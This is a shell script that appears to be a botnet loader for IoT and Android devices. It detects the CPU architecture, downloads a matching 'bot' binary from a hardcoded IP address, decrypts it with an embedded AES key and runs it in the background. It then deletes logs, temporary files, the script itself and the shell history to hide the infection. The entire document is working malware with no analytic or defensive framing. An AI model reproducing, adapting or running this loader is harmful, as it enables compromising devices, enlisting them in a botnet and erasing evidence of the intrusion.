#!/bin/sh
U=http://64.89.163.173
K=5f9c2b7e4a8d1f6c3e0b9d2f5a7c1e4b8d3f6a9c2e5b7d0f1a4c7e9b2d5f8a1c
D=/data/local/tmp
[ -d "$D" ] || D=/tmp
A=$(getprop ro.product.cpu.abi 2>/dev/null)
[ -z "$A" ] && A=$(getprop ro.product.cpu.abilist 2>/dev/null)
[ -z "$A" ] && A=$(uname -m 2>/dev/null)
A=${A%%,*}
case "$A" in
arm64-v8a|aarch64|arm64) F=bot_arm64 ;;
armeabi-v7a|armeabi-v8a|armv7l|armv7|armv8l) F=bot_armv7 ;;
armeabi|armv6l|armv6) F=bot_armv6 ;;
armv5tel|armv5l|armv5) F=bot_armv5 ;;
armv4l|armv4tl|armv4) F=bot_armv4 ;;
x86_64|amd64) F=bot_x86_64 ;;
x86|i686|i486|i586|i386) F=bot_i386 ;;
mips64el) F=bot_mips64el ;;
mips64) F=bot_mips64 ;;
mipsel|mipsle) F=bot_mipsel ;;
mips) F=bot_mips ;;
ppc64le) F=bot_ppc64le ;;
ppc64|powerpc64) F=bot_ppc64 ;;
ppc|powerpc) F=bot_ppc ;;
s390x) F=bot_s390x ;;
riscv64) F=bot_riscv64 ;;
riscv32|riscv) F=bot_riscv32 ;;
loongarch64|loongarch) F=bot_loongarch64 ;;
armeb|armv7eb|armv5teb) F=bot_armeb ;;
aarch64_be) F=bot_aarch64_be ;;
sh4|sh4eb|sh3|sh3eb) F=bot_sh4 ;;
sparc) F=bot_sparc ;;
sparc64) F=bot_sparc64 ;;
m68k) F=bot_m68k ;;
arc) F=bot_arc ;;
*)
F=bot_armv7
grep -qi aarch64 /proc/cpuinfo 2>/dev/null && F=bot_arm64
grep -qi mips /proc/cpuinfo 2>/dev/null && F=bot_mips
grep -qi x86_64 /proc/cpuinfo 2>/dev/null && F=bot_x86_64
;;
esac
T=$D/.k$RANDOM$RANDOM
n=0
while [ $n -lt 20 ]; do
if command -v curl >/dev/null 2>&1; then
curl -fsSL --connect-timeout 5 -m 60 "$U/$F" -o "$T" 2>/dev/null
elif command -v wget >/dev/null 2>&1; then
wget -q -T 20 "$U/$F" -O "$T" 2>/dev/null
else
command -v busybox >/dev/null 2>&1 && busybox wget -q -T 20 "$U/$F" -O "$T" 2>/dev/null
fi
[ -s "$T" ] && break
n=$((n+1))
sleep 2
done
[ -s "$T" ] || exit 1
if command -v openssl >/dev/null 2>&1; then
openssl enc -d -aes-256-ecb -K "$K" -in "$T" -out "$T.x" 2>/dev/null && mv -f "$T.x" "$T"
fi
chmod 755 "$T" 2>/dev/null
"$T" &
sleep 3
rm -f "$T" "$T".log 2>/dev/null
rm -f /data/local/tmp/*.log /tmp/*.log /tmp/.k* /data/local/tmp/.k* 2>/dev/null
rm -f "$0" 2>/dev/null
rm -f ~/.bash_history ~/.ash_history /data/local/tmp/.bash_history 2>/dev/null
exit 0
